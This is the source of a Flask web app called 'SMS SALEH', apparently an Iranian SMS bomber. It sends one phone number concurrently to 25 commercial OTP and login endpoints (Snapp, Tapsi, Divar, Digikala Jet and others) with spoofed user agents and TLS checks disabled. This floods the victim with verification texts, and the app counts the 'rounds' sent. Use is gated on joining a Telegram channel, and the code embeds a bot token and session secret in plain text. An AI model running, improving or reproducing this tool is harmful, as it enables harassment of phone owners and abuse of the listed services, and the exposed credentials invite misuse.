"""
SMS SALEH - Cyber SMS Sender (with Telegram Membership Gate)
"""

import os
import re
import json
import hmac
import hashlib
import requests
from threading import Thread
from flask import Flask, request, jsonify, send_from_directory, session, redirect, url_for
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

try:
    from user_agent import generate_user_agent
except ImportError:
    generate_user_agent = lambda: (
        "Mozilla/5.0 (Linux; Android 10; SM-G975F) "
        "AppleWebKit/537.36 (KHTML, like Gecko) "
        "Chrome/120.0.0.0 Mobile Safari/537.36"
    )

app = Flask(__name__)
BASE_DIR = os.path.dirname(os.path.abspath(__file__))

# ================== کلیدها و تنظیمات ==================
# این‌ها رو از BotFather و کانال خودت پر کن
BOT_TOKEN = "8660518294:AAGEKxY8aHKxK8_YRgnTXXDmPfWIWhk_7BQ"          # توکن ربات از BotFather
CHANNEL_USERNAME = "@akhbarjavid"          # یوزرنیم کانال (با @)
BOT_USERNAME = "TNT_SM_BOT"          # یوزرنیم ربات (بدون @)
SECRET_KEY = "seser3ef4rft55fy6" # برای session (تصادفی بساز)

app.secret_key = SECRET_KEY
app.config["SESSION_COOKIE_SAMESITE"] = "Lax"
app.config["SESSION_COOKIE_SECURE"] = True   # فقط HTTPS (روی Render فعاله)

SEND_ENABLED = True
# ======================================================


# ================== ۲۵ سرویس پیش‌فرض ==================
DEFAULT_SERVICES = [
    {"name": "Tapsi", "method": "POST", "url": "https://tap33.me/api/v2/user",
     "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
     "payload": {"credential": {"phoneNumber": "{local}", "role": "PASSENGER"}}},
    {"name": "Snapp", "method": "POST", "url": "https://app.snapp.taxi/api/api-passenger-oauth/v3/mutotp",
     "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
     "payload": {"cellphone": "{cc}"}},
    {"name": "Torob", "method": "GET", "url": "https://api.torob.com/a/phone/send-pin/",
     "headers": {"User-Agent": "{ua}"}, "params": {"phone_number": "{local}"}},
    {"name": "Divar", "method": "POST", "url": "https://api.divar.ir/v5/auth/authenticate",
     "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
     "payload": {"phone": "{intl}"}},
    {"name": "Digikala Jet", "method": "POST", "url": "https://api.digikalajet.ir/user/login-register/",
     "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
     "payload": {"phone": "{local}"}},
    {"name": "Sheypoor", "method": "POST", "url": "https://www.sheypoor.com/auth",
     "headers": {"Content-Type": "application/x-www-form-urlencoded", "User-Agent": "{ua}"},
     "data": {"username": "{local}"}},
    {"name": "BaSalam", "method": "POST", "url": "https://api.basalam.com/user",
     "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
     "payload": {"variables": {"mobile": "{local}"},
                 "query": "mutation verificationCodeRequest($mobile: MobileScalar!) { mobileVerificationCodeRequest(mobile: $mobile) { success } }"}},
    {"name": "SnappFood", "method": "POST", "url": "https://snappfood.ir/mobile/v2/user/loginMobileWithNoPass",
     "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
     "payload": {"cellphone": "{local}", "client": "PWA"}},
    {"name": "ShahrFarsh", "method": "POST", "url": "https://shahrfarsh.com/Account/Login",
     "headers": {"Content-Type": "application/x-www-form-urlencoded", "User-Agent": "{ua}"},
     "data": {"phoneNumber": "{local}"}},
    {"name": "Alopeyk Safir", "method": "POST", "url": "https://api.alopeyk.com/safir-service/api/v1/login",
     "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
     "payload": {"phone": "{local}"}},
    {"name": "GapFilm", "method": "POST", "url": "https://core.gapfilm.ir/api/v3.1/Account/Login",
     "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
     "payload": {"Type": 3, "Username": "{intl}", "SourceChannel": "GF_WebSite"}},
    {"name": "Otaghak", "method": "POST", "url": "https://core.otaghak.com/odata/Otaghak/Users/SendVerificationCode",
     "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
     "payload": {"userName": "{local}"}},
    {"name": "Achareh", "method": "POST", "url": "https://api.achareh.co/v2/accounts/login/",
     "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
     "payload": {"phone": "98{cc}"}},
    {"name": "Lendo", "method": "POST", "url": "https://api.lendo.ir/api/customer/auth/send-otp",
     "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
     "payload": {"mobile": "{local}"}},
    {"name": "Dastaneman", "method": "POST", "url": "https://dastaneman.com/User/SendCode",
     "headers": {"Content-Type": "application/x-www-form-urlencoded", "User-Agent": "{ua}"},
     "data": {"mobile": "0098{cc}"}},
    {"name": "Account724", "method": "POST", "url": "https://account724.com/wp-admin/admin-ajax.php",
     "headers": {"Content-Type": "application/x-www-form-urlencoded", "User-Agent": "{ua}"},
     "data": {"action": "stm_login_register", "type": "mobile", "input": "{local}"}},
    {"name": "Jabama", "method": "POST", "url": "https://taraazws.jabama.com/api/v4/account/send-code",
     "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
     "payload": {"mobile": "{local}"}},
    {"name": "Zarinplus", "method": "POST", "url": "https://api.zarinplus.com/user/zarinpal-login",
     "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
     "payload": {"phone_number": "98{cc}"}},
    {"name": "Pinket", "method": "POST", "url": "https://pinket.com/api/cu/v2/phone-verification",
     "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
     "payload": {"phoneNumber": "{local}"}},
    {"name": "Balad", "method": "POST", "url": "https://account.api.balad.ir/api/web/auth/login/",
     "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
     "payload": {"phone_number": "{local}", "os_type": "W"}},
    {"name": "Sibche", "method": "POST", "url": "https://api.sibche.com/profile/sendCode",
     "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
     "payload": {"mobile": "{local}"}},
    {"name": "Tapsi Drivers", "method": "POST", "url": "https://api.tapsi.ir/api/v2.2/user",
     "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
     "payload": {"credential": {"phoneNumber": "{local}", "role": "DRIVER"}, "otpOption": "SMS"}},
    {"name": "Snapp Market", "method": "POST", "url": "https://api.snapp.market/mart/v1/user/loginMobileWithNoPass",
     "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
     "params": {"cellphone": "{local}"}},
    {"name": "Rubika", "method": "POST", "url": "https://messengerg2c4.iranlms.ir/",
     "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
     "payload": {"api_version": "3", "method": "sendCode",
                 "data": {"phone_number": "{intl}", "send_type": "SMS"}}},
    {"name": "Bale", "method": "POST", "url": "https://api.bale.ai/v1/users/login",
     "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
     "payload": {"phone_number": "{intl}", "send_type": "SMS"}},
]


def load_services():
    path = os.path.join(BASE_DIR, "services.json")
    if os.path.exists(path):
        try:
            with open(path, "r", encoding="utf-8") as f:
                data = json.load(f)
            if isinstance(data, list) and data:
                return data
        except Exception:
            pass
    return DEFAULT_SERVICES


SERVICES = load_services()


# ================== تلگرام ==================
def check_telegram_auth(data: dict) -> bool:
    """
    بررسی صحت داده‌های ارسالی از Telegram Login Widget
    مستندات: https://core.telegram.org/widgets/login#checking-authorization
    """
    received_hash = data.get("hash")
    if not received_hash:
        return False

    # حذف hash از داده‌ها
    check_data = {k: v for k, v in data.items() if k != "hash"}
    # مرتب‌سازی بر اساس کلید
    check_string = "\n".join(f"{k}={check_data[k]}" for k in sorted(check_data))

    # محاسبه HMAC
    secret_key = hashlib.sha256(BOT_TOKEN.encode()).digest()
    hmac_hash = hmac.new(secret_key, check_string.encode(), hashlib.sha256).hexdigest()

    return hmac_hash == received_hash


def check_channel_member(chat_id: int) -> bool:
    """بررسی اینکه آیا این chat_id عضو کانال هست یا نه"""
    try:
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/getChatMember"
        r = requests.get(url, params={
            "chat_id": CHANNEL_USERNAME,
            "user_id": chat_id,
        }, timeout=10)
        data = r.json()
        if data.get("ok"):
            status = data["result"]["status"]
            return status in ("member", "administrator", "creator")
    except Exception:
        pass
    return False


# ================== نرمال‌سازی شماره ==================
def normalize_phone(raw: str):
    if not raw:
        return None
    phone = re.sub(r'\s+', '', raw.strip())
    phone = re.sub(r'[^0-9+]', '', phone)

    if phone.startswith("+98"):
        phone = phone[3:]
    elif phone.startswith("0098"):
        phone = phone[4:]
    elif phone.startswith("98") and len(phone) >= 12:
        phone = phone[2:]

    if phone.startswith("0"):
        phone = phone[1:]

    if not re.match(r'^9[0-9]{9}$', phone):
        return None

    return {
        "cc": phone,
        "local": "0" + phone,
        "intl": "+98" + phone,
        "ua": generate_user_agent(),
    }


def render(value, ctx):
    if isinstance(value, str):
        return (value.replace("{cc}", ctx["cc"])
                     .replace("{local}", ctx["local"])
                     .replace("{intl}", ctx["intl"])
                     .replace("{ua}", ctx["ua"]))
    if isinstance(value, dict):
        return {k: render(v, ctx) for k, v in value.items()}
    if isinstance(value, list):
        return [render(v, ctx) for v in value]
    return value


def send_one(svc, ctx):
    try:
        url = render(svc["url"], ctx)
        method = svc.get("method", "POST").upper()
        headers = render(svc.get("headers", {}), ctx)
        kwargs = {"timeout": 6, "headers": headers, "verify": False}
        if "payload" in svc:
            kwargs["json"] = render(svc["payload"], ctx)
        elif "params" in svc:
            kwargs["params"] = render(svc["params"], ctx)
        elif "data" in svc:
            kwargs["data"] = render(svc["data"], ctx)
        r = requests.request(method, url, **kwargs)
        return {"name": svc["name"], "status": r.status_code, "ok": r.status_code == 200}
    except Exception as e:
        return {"name": svc["name"], "status": 0, "ok": False, "error": type(e).__name__}


# ================== HTML صفحه اصلی (برنامه) ==================
HTML_APP = r"""
<!DOCTYPE html>
<html lang="fa" dir="rtl">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1, maximum-scale=1, user-scalable=no">
<title>SMS SALEH</title>
<link rel="manifest" href="/manifest.json">
<meta name="theme-color" content="#00ff41">
<meta name="mobile-web-app-capable" content="yes">
<meta name="apple-mobile-web-app-capable" content="yes">
<link rel="icon" type="image/png" href="/logo.png">
<link rel="apple-touch-icon" href="/logo.png">
<style>
  :root {
    --bg: #000;
    --card: rgba(0, 20, 0, 0.75);
    --card2: rgba(0, 40, 0, 0.9);
    --green: #00ff41;
    --green2: #00cc33;
    --green3: #008f11;
    --gold: #d4af37;
    --gold2: #f5d76e;
    --red: #ff2a2a;
    --text: #e0ffe0;
    --muted: #4d7a4d;
    --border: rgba(0, 255, 65, 0.3);
  }
  * { box-sizing: border-box; -webkit-tap-highlight-color: transparent;
      font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Tahoma, sans-serif; }
  html, body { margin: 0; padding: 0; background: #000; color: var(--text);
               min-height: 100vh; overflow-x: hidden; }
  #matrix-bg { position: fixed; inset: 0; z-index: 0; pointer-events: none; }
  .cyber-glow { position: fixed; top: 50%; left: 50%; width: 700px; height: 700px;
                transform: translate(-50%, -50%); z-index: 1; pointer-events: none;
                background: radial-gradient(circle, rgba(0,255,65,0.1) 0%, transparent 70%);
                animation: glowPulse 4s ease-in-out infinite; }
  @keyframes glowPulse { 0%,100%{opacity:.5;transform:translate(-50%,-50%) scale(1);}
                         50%{opacity:1;transform:translate(-50%,-50%) scale(1.15);} }
  .container { position: relative; z-index: 10; width: 100%; max-width: 520px;
               margin: 0 auto; padding: 24px 16px 40px; }
  .logo-wrap { display: flex; justify-content: center; margin-bottom: 8px; }
  .logo { width: 110px; height: 110px; border-radius: 50%; object-fit: cover;
          border: 2px solid var(--gold);
          box-shadow: 0 0 25px rgba(212,175,55,.6), 0 0 50px rgba(212,175,55,.3); }
  .title { text-align: center; font-size: 28px; font-weight: 900; letter-spacing: 3px;
           margin: 8px 0 4px; color: var(--green);
           text-shadow: 0 0 10px var(--green), 0 0 20px var(--green), 0 0 40px var(--green2); }
  .subtitle { text-align: center; color: var(--green3); font-size: 11px;
              margin: 0 0 24px; letter-spacing: 4px; font-family: monospace; }
  .total-counter { background: var(--card); border: 1px solid var(--border);
                   border-radius: 16px; padding: 20px; margin-bottom: 12px;
                   text-align: center; position: relative; overflow: hidden;
                   box-shadow: 0 0 10px rgba(0,255,65,.6), 0 0 30px rgba(0,255,65,.3); }
  .total-counter::before { content:''; position:absolute; top:0; left:0; width:100%; height:2px;
                           background: linear-gradient(90deg, transparent, var(--green), transparent);
                           animation: scanLine 2s linear infinite; }
  @keyframes scanLine { 0%{transform:translateX(-100%);} 100%{transform:translateX(100%);} }
  .total-label { font-size: 11px; color: var(--muted); letter-spacing: 2px;
                 margin-bottom: 8px; font-family: monospace; text-transform: uppercase; }
  .total-value { font-size: 56px; font-weight: 900; color: var(--green);
                 text-shadow: 0 0 15px var(--green), 0 0 35px var(--green2), 0 0 60px var(--green3);
                 font-variant-numeric: tabular-nums; line-height: 1; letter-spacing: 2px; }
  .stats-grid { display: grid; grid-template-columns: repeat(4, 1fr); gap: 8px; margin-bottom: 16px; }
  .stat-box { background: var(--card); border: 1px solid var(--border); border-radius: 12px;
              padding: 12px 4px; text-align: center;
              box-shadow: 0 0 8px rgba(0,255,65,.15); }
  .stat-value { font-size: 22px; font-weight: 800; display: block;
                font-variant-numeric: tabular-nums; line-height: 1.2; }
  .stat-label { font-size: 10px; color: var(--muted); margin-top: 4px; letter-spacing: .5px; }
  .stat-services .stat-value { color: #00d4ff; text-shadow: 0 0 10px #00d4ff; }
  .stat-rounds .stat-value { color: var(--gold2); text-shadow: 0 0 10px var(--gold); }
  .stat-errors .stat-value { color: var(--red); text-shadow: 0 0 10px var(--red); }
  .stat-success .stat-value { color: var(--green); text-shadow: 0 0 10px var(--green); }
  .card { background: var(--card); border: 1px solid var(--border); border-radius: 16px;
          padding: 20px; margin-bottom: 16px; box-shadow: 0 0 15px rgba(0,255,65,.1); }
  .label { font-size: 11px; color: var(--muted); margin-bottom: 8px; display: block;
           font-weight: 500; letter-spacing: 2px; font-family: monospace; text-transform: uppercase; }
  input[type="tel"] { width: 100%; padding: 16px 18px; background: var(--card2);
                      border: 1px solid var(--border); border-radius: 12px; color: var(--green);
                      font-size: 18px; outline: none;
                      direction: ltr; text-align: center; letter-spacing: 2px;
                      font-variant-numeric: tabular-nums; font-family: monospace;
                      text-shadow: 0 0 8px rgba(0,255,65,.5); }
  input[type="tel"]:focus { border-color: var(--green);
                            box-shadow: 0 0 0 3px rgba(0,255,65,.2), 0 0 20px rgba(0,255,65,.4); }
  .btn { width: 100%; padding: 16px; margin-top: 14px;
         background: linear-gradient(135deg, var(--green2), var(--green3));
         color: #000; border: none; border-radius: 12px; font-size: 17px; font-weight: 800;
         cursor: pointer; transition: transform .1s, box-shadow .2s, opacity .2s;
         letter-spacing: 3px; box-shadow: 0 0 20px rgba(0,255,65,.5); }
  .btn:active { transform: scale(.98); }
  .btn:disabled { opacity: .4; cursor: not-allowed; box-shadow: none; }
  .results { display: flex; flex-direction: column; gap: 6px; max-height: 300px; overflow-y: auto; }
  .result-item { display: flex; align-items: center; justify-content: space-between;
                 padding: 12px 14px; background: var(--card2); border-radius: 10px;
                 font-size: 14px; animation: slideIn .3s ease;
                 border-left: 3px solid var(--green3); }
  @keyframes slideIn { from{opacity:0;transform:translateX(20px);} to{opacity:1;transform:translateX(0);} }
  .result-name { font-weight: 600; color: var(--text); }
  .result-badge { display: inline-flex; align-items: center; gap: 6px; padding: 3px 10px;
                  border-radius: 999px; font-size: 11px; font-weight: 700; font-family: monospace; }
  .badge-ok { background: rgba(0,255,65,.15); color: var(--green); }
  .badge-fail { background: rgba(255,42,42,.15); color: var(--red); }
  .spinner { display: inline-block; width: 16px; height: 16px;
             border: 2px solid rgba(0,0,0,.3); border-top-color: #000;
             border-radius: 50%; animation: spin .8s linear infinite;
             vertical-align: middle; margin-left: 8px; }
  @keyframes spin { to { transform: rotate(360deg); } }
  .footer { text-align: center; color: var(--green3); font-size: 10px; margin-top: 20px;
            padding: 12px; letter-spacing: 3px; font-family: monospace; }
  @media (max-width: 400px) {
    .stats-grid { grid-template-columns: repeat(2, 1fr); }
    .total-value { font-size: 44px; }
    .title { font-size: 22px; letter-spacing: 2px; }
  }
</style>
</head>
<body>
<canvas id="matrix-bg"></canvas>
<div class="cyber-glow"></div>

<div class="container">
  <div class="logo-wrap">
    <img src="/logo.png" alt="SMS SALEH" class="logo" onerror="this.style.display='none'">
  </div>
  <h1 class="title">SMS SALEH</h1>
  <p class="subtitle">CYBER SMS SENDER</p>

  <div class="total-counter">
    <div class="total-label">Total Messages Sent</div>
    <div class="total-value" id="totalCount">0</div>
  </div>

  <div class="stats-grid">
    <div class="stat-box stat-services"><span class="stat-value" id="statServices">0</span><span class="stat-label">سرویس</span></div>
    <div class="stat-box stat-rounds"><span class="stat-value" id="statRounds">0</span><span class="stat-label">دور</span></div>
    <div class="stat-box stat-errors"><span class="stat-value" id="statErrors">0</span><span class="stat-label">خطا</span></div>
    <div class="stat-box stat-success"><span class="stat-value" id="statSuccess">0</span><span class="stat-label">موفق</span></div>
  </div>

  <div class="card">
    <span class="label">Phone Number</span>
    <input type="tel" id="phone" placeholder="09051234567 یا 9051234567"
           maxlength="15" autocomplete="off" inputmode="tel">
    <button class="btn" id="sendBtn" onclick="send()">ارسال</button>
  </div>

  <div class="card" id="resultCard" style="display:none">
    <div class="results" id="results"></div>
  </div>

  <div class="footer">SMS SALEH • CYBER EDITION</div>
</div>

<script>
const $ = (id) => document.getElementById(id);

/* Matrix background */
const canvas = $("matrix-bg"), ctx = canvas.getContext("2d");
let fontSize = 16, columns = 0, drops = [];
const chars = "ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789$+-*/=%\"'#&_(),.;:?!\\|{}<>[]^~".split("");
function initMatrix() {
  canvas.width = window.innerWidth;
  canvas.height = window.innerHeight;
  columns = Math.floor(canvas.width / fontSize);
  drops = [];
  for (let i = 0; i < columns; i++) drops[i] = Math.random() * -50;
}
function drawMatrix() {
  ctx.fillStyle = "rgba(0,0,0,0.06)";
  ctx.fillRect(0, 0, canvas.width, canvas.height);
  ctx.font = "bold " + fontSize + "px monospace";
  for (let i = 0; i < drops.length; i++) {
    const text = chars[Math.floor(Math.random() * chars.length)];
    const x = i * fontSize, y = drops[i] * fontSize;
    if (Math.random() > 0.95) { ctx.fillStyle = "#fff"; ctx.shadowColor = "#00ff41"; ctx.shadowBlur = 15; }
    else if (Math.random() > 0.85) { ctx.fillStyle = "#00ff41"; ctx.shadowColor = "#00ff41"; ctx.shadowBlur = 8; }
    else { ctx.fillStyle = "rgba(0,255,65,0.7)"; ctx.shadowBlur = 0; }
    ctx.fillText(text, x, y);
    if (y > canvas.height && Math.random() > 0.975) drops[i] = 0;
    drops[i] += 0.5;
  }
  ctx.shadowBlur = 0;
}
initMatrix();
setInterval(drawMatrix, 33);
window.addEventListener("resize", initMatrix);

/* State */
let totalSent = 0, totalErrors = 0, totalSuccess = 0, rounds = 0;

function setLoading(loading) {
  const btn = $("sendBtn");
  if (loading) {
    btn.disabled = true;
    btn.innerHTML = 'در حال ارسال <span class="spinner"></span>';
  } else {
    btn.disabled = false;
    btn.innerHTML = 'ارسال';
  }
}

function normalizeInput(v) { return v.replace(/[^0-9+]/g, ''); }

async function send() {
  const raw = $("phone").value.trim();
  if (!raw) { alert("لطفاً شماره را وارد کنید"); return; }

  setLoading(true);
  $("resultCard").style.display = "none";
  $("results").innerHTML = "";

  try {
    const res = await fetch("/send", {
      method: "POST",
      headers: {"Content-Type": "application/json"},
      body: JSON.stringify({phone: raw})
    });
    const data = await res.json();
    if (data.error) {
      $("resultCard").style.display = "block";
      $("results").innerHTML = `<div class="result-item"><span class="result-name" style="color:var(--red)">${data.error}</span></div>`;
      return;
    }
    renderResults(data.results);
  } catch (e) {
    $("resultCard").style.display = "block";
    $("results").innerHTML = `<div class="result-item"><span class="result-name" style="color:var(--red)">خطا در ارتباط با سرور</span></div>`;
  } finally {
    setLoading(false);
  }
}

function renderResults(results) {
  $("resultCard").style.display = "block";
  const okCount = results.filter(r => r.ok).length;
  const failCount = results.length - okCount;
  const prevTotal = totalSent;
  totalSent += results.length;
  totalErrors += failCount;
  totalSuccess += okCount;
  rounds++;

  animateValue("totalCount", prevTotal, totalSent, 600);
  $("statServices").textContent = results.length.toLocaleString('fa-IR');
  $("statRounds").textContent = rounds.toLocaleString('fa-IR');
  $("statErrors").textContent = totalErrors.toLocaleString('fa-IR');
  $("statSuccess").textContent = totalSuccess.toLocaleString('fa-IR');

  $("results").innerHTML = results.map(r => {
    const badge = r.ok
      ? `<span class="result-badge badge-ok">✓ ${r.status}</span>`
      : `<span class="result-badge badge-fail">✗ ${r.status || r.error || 'خطا'}</span>`;
    return `<div class="result-item"><span class="result-name">${r.name}</span>${badge}</div>`;
  }).join('');
}

function animateValue(id, start, end, duration) {
  const el = $(id), range = end - start, startTime = performance.now();
  function update(t) {
    const p = Math.min((t - startTime) / duration, 1);
    el.textContent = Math.floor(p * range + start).toLocaleString('fa-IR');
    if (p < 1) requestAnimationFrame(update);
  }
  requestAnimationFrame(update);
}

$("phone").addEventListener("input", e => e.target.value = normalizeInput(e.target.value));
$("phone").addEventListener("keydown", e => { if (e.key === "Enter") send(); });
</script>
</body>
</html>
"""


# ================== HTML صفحه لاگین (عضویت اجباری) ==================
HTML_LOGIN = r"""
<!DOCTYPE html>
<html lang="fa" dir="rtl">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1, maximum-scale=1, user-scalable=no">
<title>ورود - SMS SALEH</title>
<style>
  * { box-sizing: border-box; font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Tahoma, sans-serif; }
  html, body { margin: 0; padding: 0; background: #000; color: #e0ffe0;
               min-height: 100vh; display: flex; align-items: center; justify-content: center; }
  .box { width: 100%; max-width: 400px; padding: 30px 20px; text-align: center; }
  .logo { width: 100px; height: 100px; border-radius: 50%; border: 2px solid #d4af37;
          box-shadow: 0 0 30px rgba(212,175,55,.6); margin-bottom: 16px; object-fit: cover; }
  h1 { color: #00ff41; text-shadow: 0 0 15px #00ff41, 0 0 30px #00cc33;
       font-size: 26px; letter-spacing: 2px; margin: 0 0 6px; }
  .subtitle { color: #008f11; font-size: 11px; letter-spacing: 3px;
              margin: 0 0 28px; font-family: monospace; }
  .msg { background: rgba(0,255,65,0.08); border: 1px solid rgba(0,255,65,0.3);
         border-radius: 12px; padding: 14px; margin-bottom: 20px; font-size: 13px;
         color: #00ff41; line-height: 1.8; }
  .tg-button {
    display: inline-flex; align-items: center; justify-content: center;
    width: 100%; padding: 14px; background: #0088cc; color: #fff;
    border: none; border-radius: 10px; font-size: 15px; font-weight: 700;
    cursor: pointer; text-decoration: none;
    transition: transform 0.1s, background 0.2s;
  }
  .tg-button:hover { background: #0077b3; }
  .tg-button:active { transform: scale(0.98); }
  .check-btn {
    width: 100%; padding: 14px; background: linear-gradient(135deg, #00cc33, #008f11);
    color: #000; border: none; border-radius: 10px; font-size: 15px; font-weight: 800;
    cursor: pointer; margin-top: 12px; letter-spacing: 1px;
    box-shadow: 0 0 15px rgba(0,255,65,0.5);
  }
  .check-btn:active { transform: scale(0.98); }
  .check-btn:disabled { opacity: 0.5; cursor: not-allowed; box-shadow: none; }
  .channel-link { color: #00ff41; text-decoration: underline;
                  margin-top: 8px; display: inline-block; font-size: 14px; }
  .error { color: #ff2a2a; font-size: 13px; margin-top: 12px; }
</style>
</head>
<body>
<div class="box">
  <img src="/logo.png" alt="SMS SALEH" class="logo" onerror="this.style.display='none'">
  <h1>SMS SALEH</h1>
  <p class="subtitle">CYBER SMS SENDER</p>

  <div class="msg">
    🔒 <b>دسترسی محدود</b><br>
    برای استفاده از برنامه، لطفاً ابتدا در کانال تلگرام ما عضو شوید.
  </div>

  <a href="https://t.me/{{CHANNEL_USERNAME_NOAT}}" target="_blank" class="tg-button">
    📢 عضویت در کانال
  </a>

  <div style="margin-top: 20px;">
    <script async src="https://telegram.org/js/telegram-widget.js?22"
            data-telegram-login="{{BOT_USERNAME}}"
            data-size="large"
            data-radius="10"
            data-auth-url="https://{{HOST}}/telegram-auth"
            data-request-access="write"></script>
  </div>

  <p style="font-size: 12px; color: #4d7a4d; margin-top: 24px;">
    بعد از عضویت، روی دکمه بالا کلیک کن و با تلگرامت وارد شو.
  </p>

  <div class="error" id="errorMsg"></div>
</div>
</body>
</html>
"""


# ================== روت‌ها ==================
@app.route("/login")
def login():
    host = request.host
    html = (HTML_LOGIN
            .replace("{{CHANNEL_USERNAME_NOAT}}", CHANNEL_USERNAME.lstrip("@"))
            .replace("{{BOT_USERNAME}}", BOT_USERNAME)
            .replace("{{HOST}}", host))
    return html


@app.route("/telegram-auth")
def telegram_auth():
    """Callback از Telegram Login Widget"""
    data = request.args.to_dict()
    if not check_telegram_auth(data):
        return "خطا در تأیید هویت تلگرام", 403

    chat_id = int(data.get("id", 0))
    first_name = data.get("first_name", "")
    username = data.get("username", "")

    if not check_channel_member(chat_id):
        # عضو کانال نیست
        session["pending_chat_id"] = chat_id
        session["pending_first_name"] = first_name
        return redirect(url_for("not_member"))

    # عضو کانال هست → session بساز
    session["chat_id"] = chat_id
    session["first_name"] = first_name
    session["username"] = username
    return redirect(url_for("index"))


@app.route("/not-member")
def not_member():
    host = request.host
    return f"""
    <html lang="fa" dir="rtl">
    <head><meta charset="utf-8"><meta name="viewport" content="width=device-width, initial-scale=1">
    <title>عضو نیستید</title>
    <style>
      body {{ background:#000; color:#e0ffe0; font-family:Tahoma,sans-serif;
              display:flex; align-items:center; justify-content:center;
              min-height:100vh; margin:0; padding:20px; }}
      .box {{ max-width:400px; text-align:center; }}
      h2 {{ color:#ff2a2a; }}
      a {{ display:inline-block; padding:14px 24px; background:#0088cc; color:#fff;
           text-decoration:none; border-radius:10px; margin-top:16px; font-weight:bold; }}
      .check {{ display:inline-block; padding:14px 24px; background:#00cc33; color:#000;
                text-decoration:none; border-radius:10px; margin-top:10px; font-weight:bold; }}
    </style>
    </head>
    <body>
      <div class="box">
        <h2>❌ هنوز عضو کانال نیستید</h2>
        <p>لطفاً ابتدا در کانال تلگرام ما عضو شوید:</p>
        <a href="https://t.me/{CHANNEL_USERNAME.lstrip('@')}" target="_blank">📢 عضویت در کانال</a>
        <br>
        <a class="check" href="/check-membership">✅ عضو شدم، بررسی کن</a>
      </div>
    </body>
    </html>
    """


@app.route("/check-membership")
def check_membership():
    chat_id = session.get("pending_chat_id")
    if not chat_id:
        return redirect(url_for("login"))

    if check_channel_member(chat_id):
        session["chat_id"] = chat_id
        session.pop("pending_chat_id", None)
        return redirect(url_for("index"))
    else:
        return redirect(url_for("not_member"))


@app.route("/")
def index():
    if "chat_id" not in session:
        return redirect(url_for("login"))
    return HTML_APP


@app.route("/logout")
def logout():
    session.clear()
    return redirect(url_for("login"))


@app.route("/manifest.json")
def manifest():
    return send_from_directory(BASE_DIR, "manifest.json",
                               mimetype="application/manifest+json")


@app.route("/sw.js")
def sw():
    return send_from_directory(BASE_DIR, "sw.js",
                               mimetype="application/javascript")


@app.route("/logo.png")
def logo():
    return send_from_directory(BASE_DIR, "logo.png")


@app.route("/send", methods=["POST"])
def send():
    # چک لاگین
    if "chat_id" not in session:
        return jsonify({"error": "ابتدا وارد شوید"}), 401

    if not SEND_ENABLED:
        return jsonify({"error": "ارسال غیرفعال شده است"}), 403

    data = request.get_json(silent=True) or {}
    phone = data.get("phone", "")
    ctx = normalize_phone(phone)
    if not ctx:
        return jsonify({"error": "شماره نامعتبر است"}), 400

    results = []
    threads = []

    def worker(svc):
        results.append(send_one(svc, ctx))

    for svc in SERVICES:
        t = Thread(target=worker, args=(svc,), daemon=True)
        t.start()
        threads.append(t)

    for t in threads:
        t.join(timeout=12)

    results.sort(key=lambda x: (not x["ok"], x["name"]))
    return jsonify({"results": results})


if __name__ == "__main__":
    print("⚠️  روی http://127.0.0.1:5000 اجرا می‌شود")
    app.run(host="0.0.0.0", port=5000, debug=False)
